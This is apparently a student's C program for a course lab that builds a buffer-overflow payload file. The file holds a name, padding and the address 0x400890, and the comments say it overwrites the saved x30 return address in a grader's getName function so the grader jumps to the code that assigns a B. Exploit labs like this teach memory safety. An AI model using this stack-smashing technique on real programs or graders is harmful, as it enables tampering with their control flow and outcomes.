/*--------------------------------------------------------------------*/
/* createdataB.c                                                      */
/* Author: Zashaan Shaik                                              */
/*--------------------------------------------------------------------*/

/* Produces a file called dataB with the student name, a nullbyte, 
padding to overrun the stack, and the address of the instruction in 
main to get a B, the latter of which will overwrite getName's stored 
x30 */
#include <stdio.h>
#include <stdlib.h>

/* main method that takes in no command-line arguements and reads in no
inputs. it creates the file dataB that contains the name to be fed into
the grader program. it also writes to stderr in the case where the file
is not created successfully. in either case nothing is written to 
stdout. will return EXIT_SUCCESS if success and EXIT_FAILURE when it 
fails */
int main(void) {
    /* creates the variable that stores that address */
    unsigned long ulAddy;

    /* creates the initial file */
    FILE *pCreatedFile = fopen("dataB", "wb");

    /* checks if the file has been created properly */
    if (pCreatedFile == NULL) {
        fprintf(stderr, "dataB file not created properly initially");
        return EXIT_FAILURE;
    }

    /* writes the name into the dataB file. returns
    EXIT_FAILURE if not done properly 22 characters printed */ 
    if(fputs("Zashaan Tahaqqum Shaik", pCreatedFile) == -1) {
        fprintf(stderr, "dataB file not populated properly");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }

    /* writes the string end char into the dataB file. returns
    EXIT_FAILURE if not done properly 23 characters printed so far */
    if(fputc('\0', pCreatedFile) == -1) {
        fprintf(stderr, "dataB file string end char add failed");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }

    /* writes the extra bytes into the dataB file. returns
    EXIT_FAILURE if not done properly 48 characters printed total */
    if(fputs("steph curry for 3. bang..\0", 
        pCreatedFile) == -1) {
        fprintf(stderr, "dataB file padding add failed");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }

    /* adds the address that should be fed into the x30 position */
    ulAddy = 0x400890UL;
    if(fwrite(&ulAddy, sizeof(ulAddy), 1, pCreatedFile) != 1) {
        fprintf(stderr, "population of the target address failed");
        fclose(pCreatedFile);
        return EXIT_FAILURE;
    }

    /* closes the file now and printes and error if not done properly */
    if(fclose(pCreatedFile) == -1) {
        fprintf(stderr, "dataB file not closed properly");
        return EXIT_FAILURE;
    }

    /* if got here then file has been created successfully */
    return EXIT_SUCCESS;
}